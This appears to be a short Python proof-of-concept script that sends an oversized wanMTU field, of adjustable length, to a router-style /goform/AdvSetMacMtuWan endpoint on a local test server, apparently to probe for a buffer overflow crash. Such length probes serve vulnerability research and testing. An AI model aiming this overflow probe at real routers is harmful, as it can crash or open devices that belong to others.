import requests, sys, time
n = int(sys.argv[1]) if len(sys.argv) > 1 else 2000
data = {
 'SET': 'erger',
 'wanMTU': 'w'*n,
 'wanSpeed': '200', 'wanSpeed2': '300',
 'cloneType': 't', 'cloneType2': 'tt',
 'mac': '192.168.2.3', 'mac2': '192.168.3.4',
}
try:
    r = requests.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan', data=data, timeout=8)
    print('len', n, 'status', r.status_code, 'body', r.text[:200])
except Exception as e:
    print('len', n, type(e).__name__, e)
